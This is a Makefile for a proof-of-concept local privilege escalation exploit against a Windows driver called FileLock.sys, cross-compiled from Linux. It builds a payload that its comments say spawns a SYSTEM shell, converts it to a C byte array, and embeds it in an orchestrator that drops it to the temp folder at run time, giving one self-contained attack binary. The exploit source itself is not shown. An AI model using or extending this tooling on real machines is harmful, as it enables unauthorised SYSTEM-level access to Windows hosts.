# FileLock.sys LPE PoC - cross-build from Linux with MinGW-w64
#
#   make          build payload, generate payload.h, build orchestrator
#   make clean    remove build outputs
#
# The orchestrator embeds the SYSTEM payload via
#     #include "payload.h"
# which is generated exactly by:
#     xxd -i filelock_payload.exe > payload.h
# so a lone filelock_lpe.exe is self-contained (it drops the payload to
# %TEMP%\fl_payload_<pid>.exe when no external image is found).

CC             = x86_64-w64-mingw32-gcc
CFLAGS         = -O2 -Wall -Wextra
LDLIBS_LPE     = -lfltlib -ladvapi32 -luser32
LDLIBS_PAYLOAD = -ladvapi32 -lfltlib

all: filelock_payload.exe payload.h filelock_lpe.exe

# SYSTEM payload image (proof file + SYSTEM shell + logonui self-heal)
filelock_payload.exe: payload_exe.c
	$(CC) $(CFLAGS) -o $@ $< $(LDLIBS_PAYLOAD)

# C byte array of the payload image (unsigned char filelock_payload_exe[],
# unsigned int filelock_payload_exe_len)
payload.h: filelock_payload.exe
	xxd -i $< > $@

# orchestrator; depends on payload.h so the embed is always current
filelock_lpe.exe: filelock_lpe.c payload.h
	$(CC) $(CFLAGS) -municode -o $@ $< $(LDLIBS_LPE)

clean:
	rm -f filelock_lpe.exe filelock_payload.exe payload.h

.PHONY: all clean
